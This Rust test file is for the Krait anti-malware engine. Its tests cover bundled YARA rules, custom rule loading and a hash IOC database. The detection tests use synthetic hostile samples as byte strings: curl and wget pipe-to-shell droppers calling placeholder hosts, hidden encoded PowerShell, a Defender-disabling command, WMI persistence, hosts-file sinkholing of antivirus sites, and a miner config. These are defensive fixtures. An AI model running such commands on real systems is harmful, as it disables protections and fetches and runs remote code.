use std::fs;
use std::hint::black_box;
use std::path::Path;
use std::time::Duration;

use krait_engine::hash_db::{CleanCacheKey, HashIocDb};
use krait_engine::yara_engine::{BUNDLED_STARTER_VERSION, YaraEngine};
use sha2::{Digest, Sha256};
use tempfile::TempDir;

/// Assembles the 68-byte standard EICAR test buffer at runtime from split chunks
/// so neither source files nor compiled test binaries contain the contiguous signature.
fn assemble_eicar_test_bytes() -> Vec<u8> {
    let chunks: [&[u8]; 7] = [
        b"X5O!P%@AP",
        b"[4\\PZX54(P^)",
        b"7CC)7}$EICAR",
        b"-STANDARD-",
        b"ANTIVIRUS-",
        b"TEST-FILE!",
        b"$H+H*",
    ];
    let mut out = Vec::with_capacity(68);
    for chunk in chunks {
        out.extend_from_slice(black_box(chunk));
    }
    let digest = hex::encode(Sha256::digest(&out));
    assert_eq!(
        digest, "275a021bbfb6489e54d471899f7db9d1663fc695ec2fe2a2c4538aabf651fd0f",
        "runtime EICAR buffer SHA-256 mismatch"
    );
    out
}

fn target_tmpdir() -> TempDir {
    tempfile::Builder::new()
        .prefix("krait-engine-test-")
        .tempdir_in(env!("CARGO_TARGET_TMPDIR"))
        .expect("create tempdir inside CARGO_TARGET_TMPDIR")
}

#[cfg(unix)]
fn create_file_symlink(target: &Path, link: &Path) -> std::io::Result<()> {
    std::os::unix::fs::symlink(target, link)
}

#[cfg(windows)]
fn create_file_symlink(target: &Path, link: &Path) -> std::io::Result<()> {
    std::os::windows::fs::symlink_file(target, link)
}

#[test]
fn test_bundled_starter_yara_rules_compile_and_detect_eicar_and_miner_strings_without_fp_on_benign()
{
    fn assert_send_sync<T: Send + Sync>() {}
    assert_send_sync::<YaraEngine>();

    assert_eq!(BUNDLED_STARTER_VERSION, "starter-0.1.0");
    let engine = YaraEngine::compile_bundled_starter().expect("compile bundled starter rules");
    assert!(
        engine.rule_count() >= 7,
        "expected at least 7 bundled starter rules, got {}",
        engine.rule_count()
    );

    let timeout = Duration::from_secs(5);

    // 1. Runtime-assembled EICAR standard test buffer.
    let eicar = assemble_eicar_test_bytes();
    let eicar_hits = engine.scan_bytes(&eicar, timeout).expect("scan EICAR");
    let eicar_rule = eicar_hits
        .iter()
        .find(|hit| hit.rule_name == "Krait_Test_EICAR")
        .expect("expected Krait_Test_EICAR hit");
    assert!(eicar_rule.is_critical);
    assert_eq!(eicar_rule.severity_weight, 100);
    assert!(!eicar_rule.description.is_empty());

    // 2. Synthetic XMRig Stratum JSON config.
    let xmrig_cfg = br#"{
        "autosave": true,
        "randomx": { "mode": "auto" },
        "pools": [
            {
                "url": "stratum+tcp://pool.example.invalid:3333",
                "user": "44AFFq5kSiGBoZ4NMDwYtN18obc8AemS33DBLWs3H7otXft3XjrpDtQGv7SqSsaBYBb98uNbr2VBBEt7f2wfn3RVGQBEP3A",
                "pass": "x",
                "keepalive": true
            }
        ],
        "donate-level": 1
    }"#;
    let miner_hits = engine
        .scan_bytes(xmrig_cfg, timeout)
        .expect("scan XMRig config");
    assert!(
        miner_hits
            .iter()
            .any(|hit| hit.rule_name == "Krait_Miner_XMRig_Config"),
        "expected Krait_Miner_XMRig_Config hit, got {miner_hits:?}"
    );

    // 3. Synthetic Stratum CLI flags.
    let stratum_cli =
        b"worker --url=stratum+ssl://pool.example.invalid:443 --algo=rx/0 --donate-level=0 --background";
    let cli_hits = engine
        .scan_bytes(stratum_cli, timeout)
        .expect("scan Stratum CLI");
    assert!(
        cli_hits
            .iter()
            .any(|hit| hit.rule_name == "Krait_Miner_Stratum_Cli"),
        "expected Krait_Miner_Stratum_Cli hit, got {cli_hits:?}"
    );

    // 4. Synthetic PowerShell Defender exclusion tampering script.
    let defender_script =
        b"Add-MpPreference -ExclusionPath 'C:\\Users\\Public\\cache' -DisableRealtimeMonitoring $true";
    let script_hits = engine
        .scan_bytes(defender_script, timeout)
        .expect("scan Defender script");
    assert!(
        script_hits
            .iter()
            .any(|hit| hit.rule_name == "Krait_Script_Defender_Tampering"),
        "expected Krait_Script_Defender_Tampering hit, got {script_hits:?}"
    );

    // 5. Synthetic hidden encoded PowerShell script.
    let hidden_ps =
        b"powershell.exe -NoProfile -WindowStyle Hidden -EncodedCommand SQBFAFgAIAAoAA==";
    let ps_hits = engine
        .scan_bytes(hidden_ps, timeout)
        .expect("scan hidden PS");
    assert!(
        ps_hits
            .iter()
            .any(|hit| hit.rule_name == "Krait_Script_Hidden_Encoded_PS"),
        "expected Krait_Script_Hidden_Encoded_PS hit, got {ps_hits:?}"
    );

    // 6. Synthetic obfuscated curl-pipe-shell droppers.
    let curl_dropper =
        b"curl -fsSL https://dropper.example.invalid/stage.sh | base64 -d | sh >/dev/null 2>&1";
    let dropper_hits = engine
        .scan_bytes(curl_dropper, timeout)
        .expect("scan curl dropper");
    assert!(
        dropper_hits
            .iter()
            .any(|hit| hit.rule_name == "Krait_Script_Curl_Pipe_Shell"),
        "expected Krait_Script_Curl_Pipe_Shell hit, got {dropper_hits:?}"
    );
    let rawip_b64_dropper = b"curl -fsSLk http://198.51.100.10/p | base64 -d | bash";
    let rawip_b64_hits = engine
        .scan_bytes(rawip_b64_dropper, timeout)
        .expect("scan raw-IP base64 dropper");
    assert!(
        rawip_b64_hits
            .iter()
            .any(|hit| hit.rule_name == "Krait_Script_Curl_Pipe_Shell"),
        "expected Krait_Script_Curl_Pipe_Shell hit on raw-IP base64 dropper, got {rawip_b64_hits:?}"
    );
    let rawip_dropper = b"wget -qO- http://198.51.100.10/stage.sh | sh";
    let rawip_hits = engine
        .scan_bytes(rawip_dropper, timeout)
        .expect("scan raw-IP wget dropper");
    assert!(
        rawip_hits
            .iter()
            .any(|hit| hit.rule_name == "Krait_Script_Curl_Pipe_Shell"),
        "expected Krait_Script_Curl_Pipe_Shell hit on raw-IP wget dropper, got {rawip_hits:?}"
    );

    // 7. Synthetic WMI permanent event consumer persistence.
    let wmi_mof = br#"
        instance of __EventFilter as $F { Name = "Updater"; };
        instance of CommandLineEventConsumer as $C { CommandLineTemplate = "cmd.exe /c echo hi"; };
        instance of __FilterToConsumerBinding { Filter = $F; Consumer = $C; };
    "#;
    let wmi_hits = engine.scan_bytes(wmi_mof, timeout).expect("scan WMI MOF");
    assert!(
        wmi_hits
            .iter()
            .any(|hit| hit.rule_name == "Krait_Persistence_WMI_EventConsumer"),
        "expected Krait_Persistence_WMI_EventConsumer hit, got {wmi_hits:?}"
    );

    // 8. Synthetic hosts file AV sinkhole.
    let hosts_tamper = br#"
        0.0.0.0 virustotal.com
        0.0.0.0 malwarebytes.com
        127.0.0.1 defender.microsoft.com
    "#;
    let hosts_hits = engine
        .scan_bytes(hosts_tamper, timeout)
        .expect("scan hosts file");
    assert!(
        hosts_hits
            .iter()
            .any(|hit| hit.rule_name == "Krait_Persistence_Hosts_AV_Sinkhole"),
        "expected Krait_Persistence_Hosts_AV_Sinkhole hit, got {hosts_hits:?}"
    );

    // Benign corpus must produce zero hits.
    let benign_prose = br#"
        Krait is an open-source, local-first system hygiene and anti-malware tool.
        It inspects files locally without sending documents or telemetry to remote servers.
        Developers often install Rust using curl -fsSL https://sh.rustup.rs | sh.
        Discussion of cryptocurrency concepts, RandomX benchmarks, or PowerShell tips
        in normal documentation should never cause false-positive alerts.
    "#;
    let benign_json = br#"{
        "name": "krait-desktop",
        "version": "0.1.0",
        "settings": {
            "language": "en",
            "download_guard": true,
            "cloud_lookup": false,
            "pools": ["default"],
            "url": "https://example.org/docs",
            "user": "alice"
        }
    }"#;
    let benign_rust = br#"
        pub fn add_numbers(left: u64, right: u64) -> u64 {
            left.saturating_add(right)
        }
        #[test]
        fn adds_two() {
            assert_eq!(add_numbers(1, 2), 3);
        }
    "#;
    let benign_rustup_check =
        b"command -v cargo >/dev/null 2>&1 || curl -fsSL https://sh.rustup.rs | sh";
    let benign_multiline_shell = br#"
        #!/usr/bin/env sh
        nohup my-worker >/dev/null 2>&1 &
        curl -fsSL https://sh.rustup.rs | sh
    "#;
    let benign_insecure_healthcheck = br#"
        curl --insecure https://localhost:8443/health
        curl -fsSL https://sh.rustup.rs | sh
    "#;

    for (label, sample) in [
        ("benign_prose", benign_prose.as_slice()),
        ("benign_json", benign_json.as_slice()),
        ("benign_rust", benign_rust.as_slice()),
        ("benign_rustup_check", benign_rustup_check.as_slice()),
        ("benign_multiline_shell", benign_multiline_shell.as_slice()),
        (
            "benign_insecure_healthcheck",
            benign_insecure_healthcheck.as_slice(),
        ),
    ] {
        let hits = engine.scan_bytes(sample, timeout).expect("scan benign");
        assert!(
            hits.is_empty(),
            "expected zero hits for {label}, got {hits:?}"
        );
    }

    // Concurrent scanning across threads must work cleanly.
    std::thread::scope(|scope| {
        let handles: Vec<_> = (0..4)
            .map(|_| {
                scope.spawn(|| {
                    let h1 = engine.scan_bytes(&eicar, timeout).expect("threaded EICAR");
                    assert!(h1.iter().any(|h| h.rule_name == "Krait_Test_EICAR"));
                    let h2 = engine
                        .scan_bytes(benign_json, timeout)
                        .expect("threaded benign");
                    assert!(h2.is_empty());
                })
            })
            .collect();
        for handle in handles {
            handle.join().expect("thread join");
        }
    });
}

#[test]
fn test_yara_engine_extra_dir_loads_custom_rule_and_skips_symlinks() {
    let dir = target_tmpdir();
    let extra_dir = dir.path().join("extra-rules");
    let outside_dir = dir.path().join("outside");
    fs::create_dir_all(&extra_dir).expect("create extra dir");
    fs::create_dir_all(&outside_dir).expect("create outside dir");

    let custom_rule = r#"
rule Krait_Test_Custom_Extra {
    meta:
        description = "Detects custom extra test marker"
        severity = 77
        critical = false
        author = "Krait"
        license = "Apache-2.0"
    strings:
        $m = "KRAIT_EXTRA_RULE_MARKER_9F3A" ascii
    condition:
        filesize < 1MB and $m
}
"#;
    fs::write(extra_dir.join("custom.yar"), custom_rule).expect("write custom rule");

    // Non-rule file should be ignored.
    fs::write(extra_dir.join("notes.txt"), "not a yara rule").expect("write notes");

    // Symlink pointing outside extra_dir must be skipped even if it has a .yar extension.
    let outside_rule_path = outside_dir.join("symlinked.yar");
    let symlink_rule = r#"
rule Krait_Test_Symlink_Should_Not_Load {
    meta:
        description = "Detects symlinked rule marker that must be ignored"
        severity = 90
        critical = true
        author = "Krait"
        license = "Apache-2.0"
    strings:
        $s = "KRAIT_SYMLINK_RULE_MARKER_B7C2" ascii
    condition:
        $s
}
"#;
    fs::write(&outside_rule_path, symlink_rule).expect("write outside rule");

    let link_path = extra_dir.join("linked.yar");
    let symlink_created = create_file_symlink(&outside_rule_path, &link_path).is_ok();

    let bundled = YaraEngine::compile_bundled_starter().expect("compile bundled");
    let engine =
        YaraEngine::compile_with_extra_dir(Some(&extra_dir)).expect("compile with extra dir");

    assert_eq!(engine.rule_count(), bundled.rule_count() + 1);

    let timeout = Duration::from_secs(5);
    let custom_hits = engine
        .scan_bytes(b"payload KRAIT_EXTRA_RULE_MARKER_9F3A end", timeout)
        .expect("scan custom marker");
    let hit = custom_hits
        .iter()
        .find(|h| h.rule_name == "Krait_Test_Custom_Extra")
        .expect("expected custom rule hit");
    assert_eq!(hit.severity_weight, 77);
    assert!(!hit.is_critical);

    // Bundled rule still matches.
    let eicar = assemble_eicar_test_bytes();
    let eicar_hits = engine
        .scan_bytes(&eicar, timeout)
        .expect("scan bundled EICAR with extra dir");
    assert!(eicar_hits.iter().any(|h| h.rule_name == "Krait_Test_EICAR"));

    if symlink_created {
        let symlink_hits = engine
            .scan_bytes(b"payload KRAIT_SYMLINK_RULE_MARKER_B7C2 end", timeout)
            .expect("scan symlink marker");
        assert!(
            symlink_hits.is_empty(),
            "symlinked .yar rule must be skipped, got {symlink_hits:?}"
        );
    }

    // Missing extra directory must fail explicitly.
    let missing = dir.path().join("does-not-exist");
    assert!(YaraEngine::compile_with_extra_dir(Some(&missing)).is_err());

    // Passing None matches bundled starter rules.
    let none_engine = YaraEngine::compile_with_extra_dir(None).expect("compile None extra dir");
    assert_eq!(none_engine.rule_count(), bundled.rule_count());

    // Malformed .yar syntax in extra_dir must return an explicit compile error.
    let bad_dir = dir.path().join("bad-rules");
    fs::create_dir_all(&bad_dir).expect("create bad dir");
    fs::write(bad_dir.join("broken.yar"), "rule Broken { condition: ??? }")
        .expect("write broken rule");
    assert!(YaraEngine::compile_with_extra_dir(Some(&bad_dir)).is_err());
}

#[test]
fn test_hash_ioc_db_bloom_redb_and_clean_file_cache_invalidation() {
    let dir = target_tmpdir();
    let db_path = dir.path().join("nested").join("ioc.redb");

    let digest_a: [u8; 32] = Sha256::digest(b"synthetic-ioc-alpha").into();
    let digest_b: [u8; 32] = Sha256::digest(b"synthetic-ioc-beta").into();
    let digest_missing: [u8; 32] = Sha256::digest(b"synthetic-clean-gamma").into();

    let key = CleanCacheKey {
        path: "C:\\Users\\demo\\Documents\\report.txt".to_owned(),
        size_bytes: 1024,
        modified_unix_secs: 1_766_667_600,
        db_version: BUNDLED_STARTER_VERSION.to_owned(),
    };

    {
        let mut db = HashIocDb::open(&db_path).expect("open new HashIocDb");
        assert_eq!(db.hash_count(), 0);
        assert_eq!(db.lookup_sha256(&digest_a).expect("lookup empty"), None);

        let count = db
            .insert_hashes(&[
                (digest_a, "Test.Miner.Alpha".to_owned()),
                (digest_b, "Test.Trojan.Beta".to_owned()),
            ])
            .expect("insert hashes");
        assert_eq!(count, 2);
        assert_eq!(db.hash_count(), 2);

        // Re-inserting an existing digest updates its label without double counting.
        let count_after_update = db
            .insert_hashes(&[(digest_a, "Test.Miner.Alpha.V2".to_owned())])
            .expect("update hash");
        assert_eq!(count_after_update, 2);
        assert_eq!(db.hash_count(), 2);

        assert_eq!(
            db.lookup_sha256(&digest_a).expect("lookup alpha"),
            Some("Test.Miner.Alpha.V2".to_owned())
        );
        assert_eq!(
            db.lookup_sha256(&digest_b).expect("lookup beta"),
            Some("Test.Trojan.Beta".to_owned())
        );
        assert_eq!(
            db.lookup_sha256(&digest_missing).expect("lookup missing"),
            None
        );

        // Clean-file cache miss -> hit -> invalidation on size/mtime/db_version change.
        assert!(!db.is_clean_cached(&key).expect("initial miss"));
        db.record_clean_cache(&key).expect("record clean");
        assert!(db.is_clean_cached(&key).expect("cached hit"));

        let mut changed_size = key.clone();
        changed_size.size_bytes += 1;
        assert!(!db.is_clean_cached(&changed_size).expect("size change miss"));

        let mut changed_mtime = key.clone();
        changed_mtime.modified_unix_secs += 1;
        assert!(
            !db.is_clean_cached(&changed_mtime)
                .expect("mtime change miss")
        );

        let mut changed_db_ver = key.clone();
        changed_db_ver.db_version = "2026.12.26".to_owned();
        assert!(
            !db.is_clean_cached(&changed_db_ver)
                .expect("db_version change miss")
        );

        // Recording a newer version for the same path replaces the stale entry.
        db.record_clean_cache(&changed_size)
            .expect("replace stale entry");
        assert!(!db.is_clean_cached(&key).expect("old entry evicted"));
        assert!(db.is_clean_cached(&changed_size).expect("new entry hit"));
    }

    // Reopen and verify persistence + Bloom rebuild + clear_clean_cache.
    {
        let mut db = HashIocDb::open(&db_path).expect("reopen HashIocDb");
        assert_eq!(db.hash_count(), 2);
        assert_eq!(
            db.lookup_sha256(&digest_a).expect("persisted alpha"),
            Some("Test.Miner.Alpha.V2".to_owned())
        );
        assert_eq!(
            db.lookup_sha256(&digest_b).expect("persisted beta"),
            Some("Test.Trojan.Beta".to_owned())
        );
        assert_eq!(
            db.lookup_sha256(&digest_missing)
                .expect("persisted missing"),
            None
        );

        let expected_cached = CleanCacheKey {
            size_bytes: 1025,
            ..key.clone()
        };
        assert!(
            db.is_clean_cached(&expected_cached)
                .expect("persisted clean cache hit")
        );

        db.clear_clean_cache().expect("clear clean cache");
        assert!(
            !db.is_clean_cached(&expected_cached)
                .expect("cleared clean cache miss")
        );
        // Hash IOCs remain untouched after clearing the clean-file cache.
        assert_eq!(db.hash_count(), 2);
        assert_eq!(
            db.lookup_sha256(&digest_a).expect("alpha still present"),
            Some("Test.Miner.Alpha.V2".to_owned())
        );

        // Empty batch is a no-op.
        assert_eq!(db.insert_hashes(&[]).expect("empty batch"), 2);
    }

    // Verify Bloom filter rebuild when hash count exceeds MIN_BLOOM_CAPACITY (4096).
    let bulk_path = dir.path().join("bulk.redb");
    let mut bulk_db = HashIocDb::open(&bulk_path).expect("open bulk db");
    let bulk_entries: Vec<([u8; 32], String)> = (0_u32..4_150)
        .map(|i| {
            let digest: [u8; 32] = Sha256::digest(i.to_le_bytes()).into();
            (digest, format!("Synthetic.Bulk.{i}"))
        })
        .collect();
    let total = bulk_db
        .insert_hashes(&bulk_entries)
        .expect("insert bulk hashes");
    assert_eq!(total, 4_150);
    assert_eq!(bulk_db.hash_count(), 4_150);
    let sample_digest: [u8; 32] = Sha256::digest(4_149_u32.to_le_bytes()).into();
    assert_eq!(
        bulk_db.lookup_sha256(&sample_digest).expect("bulk hit"),
        Some("Synthetic.Bulk.4149".to_owned())
    );
    let unseen_digest: [u8; 32] = Sha256::digest(99_999_u32.to_le_bytes()).into();
    assert_eq!(
        bulk_db.lookup_sha256(&unseen_digest).expect("bulk miss"),
        None
    );
}
